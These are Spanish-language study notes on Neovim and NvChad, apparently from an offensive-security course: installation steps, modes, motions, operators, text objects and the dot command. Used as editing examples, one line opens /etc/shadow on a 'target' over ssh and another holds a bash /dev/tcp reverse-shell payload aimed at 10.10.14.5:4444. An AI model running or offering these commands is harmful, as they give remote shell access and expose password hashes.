`# linea 300`

# Notas Neovim

## Ejemplos iniciales:


 Revisar un fichero de configuración en una máquina remota

```
ssh target@10.10.14.5 -t 'nvim /etc/shadow'
```

ciw            # → cambiar la palabra bajo el cursor

qa...q         # → grabar una macro, @a para repetirla 100 veces

:%s/OLD/NEW/g  # → reemplazar en todo el fichero

<leader>th    # abrir selector de temas
<leader>ch    # abrir cheat sheet 
<ctrl>n        # abre el tree de navegacion

#telescope:

<leader>ff    # telescope usa rip grep



# Que tiene dentro

### LSP nativo :
Analizaa codigo, autocompleta, hace diagnotistico de erorres
api
terminal

###   LUA

La configuracion permite:
ide con autocompletado
high ligting
visor hexadecimal
etc

## Instalacion de Neovim 

```
sudo apt install neovim
```

#### Verificar si está instalado

```
nvim --version

# La salida muestra:
# NVIM v0.11.x
# Build type: Release
# LuaJIT 2.1.x
```

Pesa muy poco
```
du -sh /usr/bin/nvim     # ~10 MB, sin dependencias gráficas
```

### Instalacion de Neovim y NVchad
Clase 1007  https://hack4u.io/curso/neovim-para-hackers/clase/1007 

#### Github neovim
https://github.com/neovim/neovim/releases

#### Github NvChad

https://github.com/NvChad/NvChad

#### NvChad.com
Mirar el apartado de instalacion:

https://nvchad.com/


Para instalar NVchad es necesario instalar

```bash
sudo apt install gcc make

# para telescope

sudo apt install ripgrep

# para treesitter

sudo apt install tree-sitter-cli

#instalar fuente

sudo apt install ttf-jetbrains-mono-nerd

```

``` bash
# instalacion de paquetes completa

sudo apt install gcc make ripgrep tree-sitter-cli
```

### instalamos las nerd font en ubuntu:

```

mkdir -p ~/.local/share/fonts

# Descarga el archivo zip de la última versión

curl -LO https://github.com/ryanoasis/nerd-fonts/releases/latest/download/JetBrainsMono.zip

# Descomprime e instala:**

unzip JetBrainsMono.zip -d ~/.local/share/fonts/JetBrainsMono

# Actualiza la caché de fuentes:**

fc-cache -f -v

```

Limpiamos antes de instalar
```
rm -rf ~/.config/nvim
rm -rf ~/.local/state/nvim
rm -rf ~/.local/share/nvim
```

Instalamos NvChad

```
git clone https://github.com/NvChad/starter ~/.config/nvim && nvim
```


ejecuta estos dos comandos en nvim

```
:MasonInstall all
:TSInstall all
:TSInstall python
:TSInstall rust
:TSInstall bash


```

```
# borramos los archivos de .git
sudo rm -r ~/.config/nvim/.git

# asi tiene que quedar:
tree ~/.config/nvim/
```

```
/home/seotoshi/.config/nvim/
├── init.lua           # punto de entrada, carga LAziNvim y Chad
├── lazy-lock.json
├── LICENSE
├── lua
│   ├── autocmds.lua
│   ├── chadrc.lua     #configuracion de la UI
│   ├── configs
│   │   ├── conform.lua
│   │   ├── lazy.lua
│   │   └── lspconfig.lua
│   ├── mappings.lua   #mapings del usuario, atajos de teclado
│   ├── options.lua    #opciones de neovim
│   └── plugins
│       └── init.lua
└── README.md
```

este es el archivo de configuracion de los temas
```
cat .config/nvim/lua/chadrc.lua 
```

mappings del teclado
```
cat .config/nvim/lua/mappings.lua 
```

configurar plugins
```
cat .config/nvim/lua/plugins/init.lua 
```

Esto es para verificar que este todo correctamente instalado y funcionando
```
:checkhealth
```

# Ejemplos de atajos

## Modo Normal
```
yy copia la linea
dd borra la linea
p pega la linea debajo
u undo
ctrl+r redo
x borra caracter
```

## Modo insert
```
i - entra modo insert a la izquierda de la letra
a - entra modo insert a la derecha de la letra

I - shift +i - entra modo insert a la izquierda de la linea
A - shift + a - entra modo insert a la derecha de la linea

o - entra en modo insert creando una nueva linea vacia por debajo
O - shift + o - entra en modo insert creando una nueva linea vacia por arriba




```

## Modo visual

```

v - selecciona por posicion del cursor
V - selecciona por linea
ctrl + v - selecciona por bloque

```

Y así se comentan cuatro líneas a la vez añadiendo `#` delante de cada una:

```
Ctrl+v  → activar selección por bloque (cursor en la primera línea, columna 1)
jjj     → extender el bloque 3 líneas abajo
I       → entrar en Insert al inicio del bloque (I mayúscula)
# ⎵     → escribir "# " (solo se ve en la primera línea)
Esc     → al pulsar Escape, se aplica el texto a TODAS las líneas del bloque
```
### Modo Command-line

Desde aquí se lanzan los comandos propios del editor. Se activa pulsando **`:`** en modo Normal:

```
:w            → guardar el fichero
:q            → salir (falla si hay cambios sin guardar)
:wq           → guardar y salir
:q!           → salir descartando cambios
:e fichero    → abrir otro fichero
:help tema    → abrir la ayuda sobre un tema
```

## Movimiento por la pantalla

```
        k
        ↑
   h ←     → l
        ↓
        j
```

- `h` mueve a la izquierda.
- `j` mueve hacia abajo.
- `k` mueve hacia arriba.
- `l` mueve a la derecha.

### Saltar por palabras

```
w     → inicio de la siguiente palabra
b     → inicio de la palabra anterior
e     → final de la palabra actual/siguiente

W     → siguiente PALABRA (separada por espacios, ignora puntuación)
B     → PALABRA anterior
E     → final de la PALABRA actual/siguiente
```

### Movimiento dentro de la linea

0     → inicio de la línea (columna 0)
^     → primer carácter no-blanco de la línea
$     → final de la línea


## Moverte por pantallas

```
Ctrl+d    → bajar media pantalla
Ctrl+u    → subir media pantalla
Ctrl+f    → bajar una pantalla completa
Ctrl+b    → subir una pantalla completa
```

dejando el cursor donde está

```
zz        → centrar la línea actual en pantalla
zt        → mover la línea actual al tope de la pantalla
zb        → mover la línea actual al fondo de la pantalla
```

## Moverte por el fichero

```
gg        → ir a la primera línea del fichero
G         → ir a la última línea del fichero
{n}G      → ir a la línea número {n}
:{n}      → ir a la línea {n} (desde command-line)
```

Para plantarte en la línea 42 tienes dos opciones:

```
# Ejemplo: ir a la línea 42
42G
# o
:42
```



## Saltar a coincidencias %

```
%     → saltar al paréntesis/corchete/llave que empareja
```

```css
*     → buscar la palabra bajo el cursor hacia adelante
#     → buscar la palabra bajo el cursor hacia atrás
n     → siguiente coincidencia
N     → coincidencia anterior
```



## Insertar texto

En la clase de filosofía modal ya salieron las distintas formas de entrar en Insert. Aquí las tienes todas juntas:

```
i     → insertar ANTES del cursor
a     → insertar DESPUÉS del cursor
I     → insertar al INICIO de la línea (primer carácter no-blanco)
A     → insertar al FINAL de la línea
o     → abrir línea nueva DEBAJO y entrar en Insert
O     → abrir línea nueva ENCIMA y entrar en Insert
```



La diferencia entre ellas es dónde queda el cursor al empezar a escribir. Si eliges la adecuada te ahorras movimientos:

```bash
# Cursor al inicio de la línea, quiero añadir algo al final:
A         → mejor que $a (un comando en vez de dos)

# Quiero añadir una línea nueva debajo:
o         → mejor que A + Enter (un comando en vez de dos)
```



## Borrar con d

`d` es el operador de borrado. Por sí solo no hace nada, porque espera un **movimiento** que le indique **hasta dónde** borrar:

```sql
dw      → borrar desde el cursor hasta el inicio de la siguiente palabra
de      → borrar desde el cursor hasta el final de la palabra actual
db      → borrar la palabra hacia atrás
d$      → borrar desde el cursor hasta el final de la línea
d0      → borrar desde el cursor hasta el inicio de la línea
dd      → borrar la línea entera (d + d es un atajo especial)
```



Admite un número delante para multiplicar su efecto:

```kotlin
3dd     → borrar 3 líneas
d5w     → borrar las siguientes 5 palabras
2dj     → borrar la línea actual y las 2 de abajo
```



Y tiene algunos atajos que usarás a diario:

```scss
D       → borrar hasta el final de la línea (equivalente a d$)
x       → borrar el carácter bajo el cursor (como Supr)
X       → borrar el carácter antes del cursor (como Backspace)
```



> **Importante**: lo que borras con `d` no se pierde. Neovim lo guarda en un registro y puedes recuperarlo con `p`, así que en la práctica funciona más como "cortar" que como "borrar".

## Cambiar con c

`c` elimina el texto y te deja directamente en Insert para escribir lo nuevo. Hace en un solo paso lo que harías con `d` seguido de `i`:

```sql
cw      → borrar hasta la siguiente palabra y entrar en Insert
ce      → borrar hasta el final de la palabra y entrar en Insert
cb      → borrar la palabra hacia atrás y entrar en Insert
c$      → borrar hasta el final de la línea y entrar en Insert
cc      → borrar la línea entera y entrar en Insert
```

Copiar

También tiene sus atajos:

```sql
C       → cambiar hasta el final de la línea (equivalente a c$)
s       → borrar el carácter bajo el cursor y entrar en Insert
S       → borrar la línea entera y entrar en Insert (equivalente a cc)
```

Copiar

Imagina que quieres sustituir la IP de esta línea:

```shell
# Línea: target="192.168.1.1"
# Cursor al inicio de la IP, quiero cambiarla:
ct"     → borra 192.168.1.1 (hasta la comilla, sin incluirla) y entra en Insert
```

Copiar

`c` acaba siendo el operador que más se usa en el día a día. Te permite reescribir cualquier trozo de texto con una sola orden.

## Copiar con y

`y` copia sin borrar nada. En la jerga de Vim no se dice "copy" sino "yank":

```cpp
yw      → copiar hasta la siguiente palabra
ye      → copiar hasta el final de la palabra
y$      → copiar hasta el final de la línea
y0      → copiar hasta el inicio de la línea
yy      → copiar la línea entera
```

Copiar

Igual que el resto de operadores, acepta un número:

```undefined
3yy     → copiar 3 líneas
y5w     → copiar las siguientes 5 palabras
```

Copiar

Y su atajo en mayúscula:

```cpp
Y       → copiar hasta el final de la línea (equivalente a y$)
```

Copiar

> **Ojo**: en Vim, `Y` copia la línea entera igual que `yy`. Neovim lo cambió para que se comporte como `D` y `C`, así que copia desde el cursor hasta el final de la línea.

## Pegar con p

```css
p       → pegar DESPUÉS del cursor (o debajo si se copió una línea)
P       → pegar ANTES del cursor (o encima si se copió una línea)
```

Copiar

Lo que más vas a repetir es duplicar una línea:

```css
yy      → copiar una línea
p       → pegarla debajo
```

Copiar

O moverla a otro sitio:

```css
dd      → cortar la línea
j       → bajar al destino
p       → pegar debajo
```

Copiar

## Deshacer y rehacer

```scss
u         → deshacer (undo) — cada pulsación deshace un cambio
Ctrl+r    → rehacer (redo) — rehace lo que se deshizo
```

Copiar

El historial de deshacer de Neovim es muy amplio. Puedes pulsar `u` todas las veces que necesites hasta volver al estado que buscas.

> **Detalle**: para Neovim, un "cambio" es todo lo que escribes desde que entras en Insert hasta que sales. Si escribes tres líneas de golpe y pulsas Esc, un único `u` se las lleva todas. Salir de Insert con frecuencia te da puntos de vuelta atrás más finos.

## Reemplazar sin pasar por Insert con r y R

```scss
r{c}    → reemplazar el carácter bajo el cursor por {c} (no entra en Insert)
R       → modo Replace — sobreescribe carácter a carácter (como la tecla Insert clásica)
```

Copiar

`r` viene de perlas para arreglar un único carácter:

```bash
# Línea: port=81
# Cursor sobre el '1', quiero cambiar 81 por 80:
r0      → reemplaza el '1' por '0' → port=80

# Línea: 192.168.1.50
# Cursor sobre el '5', quiero cambiarlo por un '1':
r1      → reemplaza el '5' por '1' → 192.168.1.10
```

Copiar

En el día a día tirarás de `r` para retocar un dígito de una IP, un signo o una letra suelta. `R` casi no lo usarás.

## Operadores y movimientos juntos

Aquí está la clave de todo. Cualquiera de los operadores (`d`, `c`, `y`) se combina con cualquiera de los movimientos que ya conoces:

```r
Operador + Movimiento = Acción
─────────────────────────────────
d        + w          = borrar palabra
c        + $          = cambiar hasta fin de línea
y        + }          = copiar hasta el siguiente párrafo
d        + f"         = borrar hasta la siguiente comilla (incluida)
c        + t)         = cambiar hasta antes del paréntesis de cierre
d        + G          = borrar desde aquí hasta el final del fichero
y        + gg         = copiar desde aquí hasta el inicio del fichero
```

Copiar

Gracias a esto no tienes que aprenderte cientos de combinaciones. Te basta con conocer los operadores por un lado y los movimientos por otro para **componer** lo que necesites. En la clase "Operadores y movimientos - el modelo verbo + sustantivo" entraremos a fondo en esta gramática.

## Resumen

```css
Operación     Tecla    Con línea entera    Hasta fin de línea
───────────────────────────────────────────────────────────
Borrar        d        dd                  D
Cambiar       c        cc / S              C
Copiar        y        yy                  Y
Pegar         p / P
Deshacer      u
Rehacer       Ctrl+r
Reemplazar    r / R
```

Copiar

## Puntos clave

- `i a I A o O` te meten en Insert, cada uno con el cursor en una posición distinta.
- `d` borra, `c` borra y te deja en Insert e `y` copia. Los tres funcionan con cualquier movimiento.
- `dd`, `cc` e `yy` actúan sobre la línea completa. `D`, `C` e `Y` llegan hasta el final de la línea.
- `p` pega detrás del cursor y `P` delante.
- `u` deshace y `Ctrl+r` rehace. Todo lo escrito en una misma entrada a Insert cuenta como un solo cambio.
- `r` sustituye un carácter sin entrar en Insert.
- La fórmula **operador + movimiento** es la base de toda la edición en Neovim.

Guardar y salir
Estos son los comandos que vas a necesitar desde el primer momento:

:w              → guardar el fichero (write)
:q              → salir (quit) — falla si hay cambios sin guardar
:wq             → guardar y salir
:q!             → salir descartando cambios (forzar)
:wq!            → guardar y salir forzando (útil con ficheros read-only)
ZZ              → guardar y salir (atajo desde Normal, sin escribir :)
ZQ              → salir sin guardar (atajo desde Normal)
Copiar
ZZ y ZQ resultan muy prácticos porque se lanzan desde modo Normal sin abrir la línea de comandos.

Guardar con otro nombre
:w nuevo_nombre.sh       → guardar una copia con otro nombre (el buffer sigue apuntando al original)
:saveas otro.sh          → guardar con otro nombre Y cambiar el buffer al nuevo fichero
Copiar
Parecen lo mismo, pero no lo son:

Con :w otro.sh se genera otro.sh y tú sigues trabajando sobre el fichero original. Cada :w posterior guardará en el original.
Con :saveas otro.sh también se genera la copia, pero el buffer pasa a apuntar a ella. A partir de ese momento estás editando otro.sh.
Abrir ficheros
Desde la terminal
# Abrir un fichero
nvim script.sh

# Abrir varios ficheros (se cargan como buffers)
nvim exploit.py payload.sh config.yml

# Abrir en una línea concreta
nvim +42 script.sh          # abre en la línea 42
nvim +/TODO script.sh       # abre en la primera aparición de "TODO"
Copiar
Con Neovim ya abierto
:e fichero.sh               → abrir un fichero (edit)
:e /etc/passwd              → abrir con ruta absoluta
:e %:h/otro.sh              → abrir en el mismo directorio que el fichero actual
Copiar
En la línea de comandos, % equivale al fichero que tienes abierto y %:h a la carpeta donde está. Es la forma más rápida de abrir otro fichero que se encuentra junto al actual sin escribir la ruta completa.

El explorador de ficheros nvim-tree
NVChad trae nvim-tree para navegar por las carpetas del proyecto. Lo muestras y lo ocultas con un solo atajo:

Ctrl+n          → abrir/cerrar el árbol de ficheros
Copiar
Una vez dentro del árbol tienes estas acciones:

Enter           → abrir fichero o expandir/colapsar directorio
a               → crear nuevo fichero o directorio (terminar con / para directorio)
d               → borrar fichero/directorio
r               → renombrar
c               → copiar
p               → pegar
x               → cortar
q               → cerrar el árbol
Copiar
Para recorrerlo te mueves con j y k, igual que en cualquier fichero.

Buscar ficheros con Telescope
Para localizar ficheros NVChad incluye Telescope, que filtra los resultados de forma difusa mientras escribes:

Space + f + f   → buscar ficheros por nombre (find files)
Space + f + w   → buscar texto dentro de ficheros (find word / live grep)
Space + f + b   → buscar entre buffers abiertos (find buffers)
Space + f + o   → ficheros abiertos recientemente (find old files)
Copiar
Basta con teclear un trozo del nombre para que la lista se vaya reduciendo al momento. Abres el resultado con Enter o cancelas con Esc.

En proyectos con muchas carpetas es la opción más cómoda, porque te evita ir abriendo directorios uno a uno hasta dar con el fichero.

Información del fichero
:f              → mostrar nombre del fichero, estado y posición
Ctrl+g          → lo mismo (atajo desde Normal)
Copiar
En NVChad la statusline ya te enseña el nombre del fichero, el modo y la posición del cursor. Estos comandos quedan para alguna consulta puntual.

Crear ficheros nuevos
:e nuevo_script.sh          → abre un buffer nuevo (el fichero no existe aún en disco)
Copiar
Mientras no ejecutes :w, ese fichero solo existe en memoria como buffer. Puedes empezar a escribir tranquilamente y decidir más tarde si lo guardas o lo tiras con :q!.

También puedes crearlo desde nvim-tree pulsando a, escribiendo el nombre y confirmando con Enter.

Recargar un fichero
A veces un fichero cambia mientras lo tienes abierto porque lo ha modificado un script, otro proceso u otro editor. Para traer la versión que hay en disco tienes dos opciones:

:e              → recargar el fichero actual desde disco (sin argumento = recargar el mismo)
:e!             → forzar recarga descartando cambios locales
Copiar
Ficheros sin permisos de escritura
Si abres un fichero sobre el que no tienes permiso de escritura, Neovim te avisará en cuanto intentes guardar:

# Si se abre un fichero sin permisos de escritura:
nvim /etc/hosts
# Al intentar :w → error: E45: 'readonly' option is set

# Opciones:
:w!                         → forzar escritura (funciona si el usuario es propietario)
:w /tmp/hosts_copia         → guardar una copia donde sí se tenga permiso
Copiar
Cuando se trata de ficheros del sistema, lo más sencillo es abrirlos directamente como root:

# Para ficheros del sistema, abrir con sudo:
sudo nvim /etc/hosts
Copiar
Puntos clave
:w guarda, :q sale, :wq hace las dos cosas y :q! sale sin guardar. Desde Normal tienes ZZ y ZQ como atajos.
:e fichero abre un fichero y nvim +42 fichero lo abre directamente en la línea 42.
Ctrl+n muestra el explorador nvim-tree, donde a crea, d borra y r renombra.
Space + f + f busca ficheros con Telescope y Space + f + w busca texto dentro de ellos.
:e sin argumentos recarga el fichero actual y :e! lo recarga tirando tus cambios.
%:h es la carpeta del fichero actual, muy útil en comandos como :e %:h/otro.sh.
Un buffer nuevo no llega al disco hasta que lo guardas con :w.


## Clase de repaso
## Vim tiene gramática

Lo que separa a Neovim del resto de editores no es la cantidad de atajos, sino que las ediciones siguen una **gramática**. Igual que en una frase, cada orden se arma juntando piezas:

```undefined
Operador  +  Movimiento  =  Acción
(verbo)      (sustantivo)
```

Copiar

- El **operador** es la acción que quieres hacer, como borrar, cambiar, copiar o indentar.
- El **movimiento** marca el alcance, ya sea una palabra, el resto de la línea, el texto hasta una comilla o un párrafo entero.

Si juntas `d` (borrar) con `w` (palabra) obtienes `dw`, que borra una palabra.

No tienes que aprenderte `dw` como si fuera un comando aparte. Lo lees como "borrar palabra" porque ya conoces cada pieza. Lo interesante es que esas mismas piezas encajan entre sí en cualquier orden:

```ruby
dw    → borrar palabra
cw    → cambiar palabra
yw    → copiar palabra
d$    → borrar hasta fin de línea
c$    → cambiar hasta fin de línea
y$    → copiar hasta fin de línea
```

Copiar

Con N operadores y M movimientos tienes a tu alcance **N × M combinaciones** sin estudiarte ninguna de memoria.

## Los operadores principales

```r
d     → delete (borrar)
c     → change (borrar + entrar en Insert)
y     → yank (copiar)
>     → indentar a la derecha
<     → indentar a la izquierda
=     → auto-indentar
gU    → convertir a MAYÚSCULAS
gu    → convertir a minúsculas
g~    → invertir mayúsculas/minúsculas
```

Copiar

Todos siguen la misma regla. Pones el operador y a continuación el movimiento.

## Operadores con cada tipo de movimiento

Vamos a recuperar los movimientos de la clase de navegación y a usarlos ahora como sustantivos.

### Movimientos de palabra

```kotlin
dw    → borrar desde el cursor hasta el inicio de la siguiente palabra
de    → borrar hasta el final de la palabra actual
db    → borrar la palabra hacia atrás
cw    → cambiar hasta la siguiente palabra
ce    → cambiar hasta el final de la palabra
cb    → cambiar la palabra hacia atrás
yw    → copiar hasta la siguiente palabra
```

Copiar

### Movimientos de línea

```cpp
d$    → borrar hasta el final de la línea
d0    → borrar hasta el inicio de la línea
d^    → borrar hasta el primer carácter no-blanco
c$    → cambiar hasta el final de la línea
y0    → copiar hasta el inicio de la línea
```

Copiar

### Con f y t

```bash
df"   → borrar hasta la siguiente comilla (incluida)
dt"   → borrar hasta ANTES de la siguiente comilla
cf)   → cambiar hasta el siguiente paréntesis (incluido)
ct)   → cambiar hasta ANTES del paréntesis
yt:   → copiar hasta ANTES de los dos puntos
```

Copiar

Cuando los combinas con un operador, elegir entre `f` y `t` cambia mucho el resultado:

```shell
# Línea: echo "192.168.1.1"
# Cursor sobre el primer 1 de la IP, quiero borrar solo lo de dentro de las comillas:
# Con f:  df"  → borra la IP y también la comilla de cierre
# Con t:  dt"  → borra la IP hasta ANTES de la comilla (la deja)
```

Copiar

### Movimientos de fichero y de bloque

```css
dG    → borrar desde aquí hasta el final del fichero
dgg   → borrar desde aquí hasta el inicio del fichero
d}    → borrar hasta el siguiente párrafo (bloque de líneas vacías)
y}    → copiar hasta el siguiente párrafo
c}    → cambiar hasta el siguiente párrafo
>}    → indentar hasta el siguiente párrafo
```

Copiar

## Operador doble para la línea entera

Si pulsas el mismo operador dos veces seguidas, se aplica a **toda la línea** en la que está el cursor:

```ruby
dd    → borrar la línea entera
cc    → cambiar la línea entera (borra y entra en Insert)
yy    → copiar la línea entera
>>    → indentar la línea a la derecha
<<    → indentar la línea a la izquierda
==    → auto-indentar la línea
gUU   → línea entera a MAYÚSCULAS
guu   → línea entera a minúsculas
```

Copiar

## Número, operador y movimiento

Si añades un **número**, la acción se repite esas veces:

```css
3dd   → borrar 3 líneas
d3w   → borrar las 3 siguientes palabras
5>>   → indentar 5 líneas
c3e   → cambiar las 3 siguientes palabras
2yy   → copiar 2 líneas
gU3w  → 3 palabras a mayúsculas
```

Copiar

Da igual ponerlo delante del operador o delante del movimiento, el resultado es el mismo:

```ini
3dw   = d3w   → borrar 3 palabras
2dd   = d2d   → borrar 2 líneas (aunque 2dd es más natural)
```

Copiar

## Operadores en modo Visual

Otra forma de trabajar es invertir el orden. Primero seleccionas el texto y después aplicas el operador sobre la selección:

```css
v     → entrar en Visual
(mover para seleccionar)
d     → borrar la selección
c     → cambiar la selección
y     → copiar la selección
>     → indentar la selección
gU    → selección a mayúsculas
```

Copiar

Viene bien cuando no tienes claro qué movimiento cubre justo lo que quieres, porque ves el alcance antes de actuar. A cambio, gastas más pulsaciones que con la fórmula directa:

```bash
# Borrar 3 palabras:
d3w           → 3 pulsaciones (operador + número + movimiento)
v3wd          → 4 pulsaciones (visual + número + movimiento + operador)
```

Copiar

Si sabes hasta dónde quieres llegar, usa operador + movimiento. Deja el modo Visual para cuando dudes del alcance.

## Un ejemplo de principio a fin

Partimos de un script de Python con una IP escrita a mano. Fíjate en cómo cada paso se lee como una frase:

```makefile
# Fichero: un script de Python con una IP hardcodeada

target = "192.168.1.50"
timeout = 30
port = 8080

# Quiero cambiar la IP:
# Cursor en la línea del target
f"     → saltar a la primera comilla
ci"    → cambiar dentro de las comillas (esto es un text object, siguiente clase)

# Quiero borrar las dos últimas líneas:
2G     → ir a la línea de timeout (o j para bajar)
2dd    → borrar 2 líneas

# Quiero copiar la primera línea y pegarla abajo:
gg     → ir a la primera línea
yy     → copiar la línea
G      → ir al final
p      → pegar debajo

# Quiero indentar todo el bloque:
gg     → inicio
>G     → indentar desde aquí hasta el final del fichero
```



## ¿Qué es un text object?

En la clase "Operadores y movimientos - el modelo verbo + sustantivo" vimos que `d`, `c` o `y` se combinan con movimientos. Los text objects son otra clase de sustantivo. Un movimiento indica una **dirección**, como "hasta la siguiente palabra" o "hasta el final de la línea". Un text object, en cambio, señala un **trozo de texto completo**, como "esta palabra entera", "lo que hay entre estas comillas" o "el bloque entre estas llaves".

Lo que los hace tan potentes es que **no dependen de dónde esté el cursor**. Basta con que estés en cualquier punto de una palabra para que `iw` la coja entera. Del mismo modo, si estás en cualquier sitio entre dos comillas, `i"` toma todo su contenido.

```css
Operador + Movimiento    → desde el cursor hacia un destino
Operador + Text Object   → el bloque completo, sin importar dónde esté el cursor dentro
```

Copiar

## Los prefijos i (inner) y a (around)

Todos los text objects existen en dos versiones:

- **`i`** (inner) se queda con el **interior** y deja fuera los delimitadores.
- **`a`** (around) coge el contenido **junto con** sus delimitadores y el espacio que lo rodea.

```bash
# Línea: echo "192.168.1.50"
# Cursor en cualquier parte de la IP:

ci"    → cambia el contenido DENTRO de las comillas → las comillas quedan: ""
ca"    → cambia las comillas Y su contenido → se borra todo: echo▏
di"    → borra el contenido dentro → echo ""
da"    → borra comillas incluidas → echo
yi"    → copia solo la IP
ya"    → copia la IP con comillas
```

Copiar

## Palabras

```java
iw    → inner word (la palabra, sin espacios alrededor)
aw    → a word (la palabra + el espacio que la sigue)
iW    → inner WORD (separada por espacios, ignora puntuación)
aW    → a WORD + espacio
```

Copiar

Fíjate en cómo queda la línea con cada uno:

```sql
# Línea: local target = "192.168.1.50"
# Cursor sobre "target":

diw   → borra "target"           → local  = "192.168.1.50"
daw   → borra "target" + espacio → local = "192.168.1.50"
ciw   → cambia "target"          → local ▏ = "192.168.1.50"
yiw   → copia "target"
```

Copiar

Es muy probable que `iw` acabe siendo el text object que más uses. Coge la palabra completa aunque el cursor esté en mitad de ella.

## Delimitadores

### Comillas

```perl
i"    → dentro de comillas dobles
a"    → incluyendo las comillas dobles
i'    → dentro de comillas simples
a'    → incluyendo las comillas simples
i`    → dentro de backticks
a`    → incluyendo los backticks
```

Copiar

Un caso muy típico es cambiar una cabecera en una petición con curl:

```php
# Línea: curl -H "Authorization: Bearer token123"
# Cursor en cualquier parte entre las comillas:

ci"   → borra el contenido y entra en Insert para escribir el nuevo header
di"   → borra el contenido, deja las comillas vacías: curl -H ""
yi"   → copia "Authorization: Bearer token123" (sin las comillas)
```

Copiar

### Paréntesis, corchetes y llaves

```css
i(  o  i)  o  ib    → dentro de paréntesis
a(  o  a)  o  ab    → incluyendo los paréntesis
i[  o  i]            → dentro de corchetes
a[  o  a]            → incluyendo los corchetes
i{  o  i}  o  iB    → dentro de llaves
a{  o  a}  o  aB    → incluyendo las llaves
i<  o  i>            → dentro de angle brackets
a<  o  a>            → incluyendo los angle brackets
```

Copiar

Cuando hay paréntesis anidados, un número delante te permite subir de nivel:

```css
# Línea: if (( port >= 1 && port <= 65535 )); then
# Cursor dentro de los paréntesis:

ci(   → cambia la condición entera dentro de los paréntesis interiores
di(   → borra la condición, deja: if (()); then
2di(  → actúa sobre el paréntesis exterior, deja: if (); then
```

Copiar

Con los argumentos de una función pasa lo mismo:

```python
# Línea: resultado = calcular(host, puerto, timeout)
# Cursor en cualquier parte dentro de los paréntesis:

ci(   → borra los argumentos y entra en Insert para escribir los nuevos
di(   → borra los argumentos: resultado = calcular()
yi(   → copia "host, puerto, timeout"
```

Copiar

### Llaves y bloques de código

```bash
# Bloque:
function scan() {
    for host in "${targets[@]}"; do
        ping -c1 "$host"
    done
}
# Cursor en cualquier línea dentro de las llaves:

di{   → borra todo el contenido de la función (deja las llaves vacías)
ci{   → borra el contenido y entra en Insert
yi{   → copia todo el cuerpo de la función
>i{   → indenta todo el contenido de la función
```

Copiar

En código vas a tirar de `ci{` y `di{` constantemente. Con ellos actúas de golpe sobre el cuerpo completo de una función, un `if`, un `for` o cualquier otro bloque.

## Etiquetas HTML y XML

```css
it    → dentro de un tag HTML/XML
at    → incluyendo los tags de apertura y cierre
```

Copiar

Muy útil cuando retocas una web o el contenido de un XML:

```html
<!-- Línea: <h1>Título de la página</h1> -->
<!-- Cursor en cualquier parte del texto: -->

cit   → cambia "Título de la página" → <h1>▏</h1>
dat   → borra todo incluyendo los tags
yit   → copia solo el texto interior
```

Copiar

## Párrafos

```css
ip    → inner paragraph (bloque de líneas sin líneas vacías)
ap    → a paragraph (incluye la línea vacía que sigue)
```

Copiar

Para Neovim, un párrafo es cualquier grupo de líneas seguidas que acaba en una línea vacía:

```ini
# Bloque de código separado por líneas vacías:
target="10.10.14.5"
port=4444

payload="bash -i >& /dev/tcp/$target/$port 0>&1"

# Cursor en la primera línea, dip borra las dos primeras líneas (hasta la línea vacía)
```

Copiar

## Text objects en modo Visual

Si quieres comprobar qué vas a tocar antes de hacerlo, combínalos con el modo Visual:

```css
vi"   → selecciona visualmente el contenido dentro de comillas
va{   → selecciona visualmente el bloque con llaves incluidas
viw   → selecciona visualmente la palabra
vip   → selecciona visualmente el párrafo
```

Copiar

La selección queda resaltada en pantalla. Si es la que buscabas, aplicas `d` para borrar, `c` para cambiar o `y` para copiar.

## Los que más vas a usar

```scss
ciw     → cambiar la palabra bajo el cursor (el más frecuente)
ci"     → cambiar el contenido entre comillas
ci(     → cambiar los argumentos de una función
ci{     → cambiar el cuerpo de un bloque
diw     → borrar una palabra
daw     → borrar una palabra + espacio (para eliminarla de una lista)
da"     → borrar una cadena con sus comillas
yi{     → copiar el cuerpo de una función
yiw     → copiar la palabra bajo el cursor
>i{     → indentar el contenido de un bloque
```

Copiar

## Text object o movimiento

Compara estas dos órdenes, que parecen similares:

```bash
# Borrar desde el cursor hasta la siguiente comilla:
df"     → movimiento (depende de la posición del cursor)

# Borrar TODO lo que hay dentro de las comillas:
di"     → text object (no importa dónde esté el cursor dentro)
```

Copiar

Cuando quieras actuar sobre un **bloque entero**, sea una palabra, una cadena o un bloque de código, elige un text object. Cuando quieras ir **desde el cursor hasta un punto concreto**, usa un movimiento.

## Puntos clave

- Un text object representa un **bloque completo** de texto y no una dirección.
- Con `i` (inner) obtienes el contenido sin delimitadores y con `a` (around) lo obtienes con ellos.
- `iw` y `aw` trabajan con palabras, `i"` y `a"` con cadenas, `i{` y `a{` con bloques de código e `i(` y `a(` con argumentos.
- Sirven con cualquier operador, ya sea `d`, `c`, `y`, `>`, `<`, `gU` o `gu`.
- En la edición diaria los reyes son `ciw` para cambiar una palabra y `ci"` para cambiar una cadena.
- Da igual en qué parte del bloque esté el cursor, el resultado es el mismo.
- Con `viw` o `vi"` ves la selección antes de aplicar el operador.

# el punto

La tecla `.` vuelve a ejecutar el **último cambio** que hiciste. Es una sola tecla y es de las que más tiempo te van a ahorrar.

Para Neovim, un cambio es cualquier acción que altera el texto, ya sea borrar, insertar, cambiar, reemplazar o indentar. Al pulsar `.` se repite esa misma acción tal cual, pero en el punto donde tengas ahora el cursor.

```less
# Ejemplo básico:
dd      → borrar una línea
j       → bajar a la siguiente
.       → borrar esa línea también
j       → bajar
.       → borrar otra más
```

Copiar

Sin el punto tendrías que volver a teclear `dd` en cada línea. Con él haces la acción una vez y la repites pulsando una sola tecla.

## ¿Qué se considera el último cambio?

El punto repite la última acción que modificó el buffer. Todo esto son cambios:

```bash
dd      → borrar línea                    → . repite dd
dw      → borrar palabra                  → . repite dw
ciw     → cambiar palabra + texto + Esc   → . repite todo (borrar + texto nuevo)
x       → borrar carácter                 → . repite x
>>      → indentar línea                  → . repite >>
r0      → reemplazar por '0'             → . repite r0
A; Esc  → añadir ";" al final de línea   → . repite A; Esc
```

Copiar

En cambio, estas acciones **no** cuentan porque no tocan el texto:

```bash
j k h l   → moverse
/patrón   → buscar
yy        → copiar (no modifica el buffer)
u         → deshacer
```

Copiar

> **Clave**: desde que entras en Insert hasta que pulsas Esc, todo cuenta como **un único cambio**. Si haces `ciw`, escribes "nueva_ip" y sales con Esc, el punto repetirá las dos cosas, borrar la palabra y escribir "nueva_ip".

## Usos habituales

### Cambiar una palabra solo en algunos sitios

